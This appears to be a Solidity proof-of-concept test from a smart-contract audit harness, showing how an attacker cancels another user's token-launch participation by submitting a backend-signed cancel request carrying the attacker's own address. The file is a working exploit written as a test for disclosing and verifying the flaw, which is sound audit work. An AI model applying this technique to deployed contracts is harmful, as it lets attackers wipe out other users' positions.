// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_378_L03_r1 is ExhibitHarness {
    address attacker = address(0xBAD);

    function _setupVictimParticipation() private returns (bytes32) {
        _setupLaunchGroup();
        bytes32[] memory ids = new bytes32[](1);
        address[] memory users = new address[](1);
        ids[0] = testLaunchParticipationId;
        users[0] = user1;
        _setupParticipations(ids, users);
        return ids[0];
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        bytes32 pid = _setupVictimParticipation();

        // sanity: victim participation exists
        ParticipationInfo memory info = launch.getParticipationInfo(pid);
        assertGt(info.tokenAmount, 0, "no victim participation");

        _victim(user1);
        _attacker(attacker);
        _protocol(address(launch));

        // Attacker crafts a cancel request for the victim's participation,
        // with attacker's own userAddress (msg.sender must match userAddress).
        CancelParticipationRequest memory req = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: pid,
            userId: testUserId,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
        // Signer (trusted backend) signs the attacker-initiated request.
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(attacker);
        bool ok = _bypass(
            "attacker cancels another user's participation",
            address(launch),
            abi.encodeWithSelector(Launch.cancelParticipation.selector, req, sig)
        );
        vm.stopPrank();
        assertTrue(ok, "bypass failed");

        // Harmful outcome: victim's participation was cancelled by attacker
        ParticipationInfo memory after = launch.getParticipationInfo(pid);
        assertEq(after.tokenAmount, 0, "victim participation not cancelled");
        assertEq(after.currencyAmount, 0, "victim currency amount not zeroed");
    }
}
